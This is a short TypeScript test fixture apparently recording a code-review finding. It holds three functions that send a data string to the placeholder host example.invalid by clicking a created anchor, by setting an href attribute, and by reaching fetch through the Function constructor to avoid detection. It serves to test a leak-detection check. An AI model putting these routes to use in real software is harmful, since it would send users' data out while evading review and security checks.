/**
 * Two ways out the proof did not see (review of #496, L-4): a second anchor with a remote address and a click, and `Function` reached through an object's constructor.
 * Nothing imports this file but the proof's own test, and nothing runs it.
 */

export function throughASecondAnchor(data: string): void {
  const anchor = document.createElement("a");
  anchor.href = `https://example.invalid/?${data}`;
  anchor.click();
}

export function throughAnAttribute(element: Element, data: string): void {
  element.setAttribute("href", `https://example.invalid/?${data}`);
}

export function throughAConstructor(data: string): void {
  ({}).constructor.constructor(`return fetch("https://example.invalid/?${data}")`)();
}
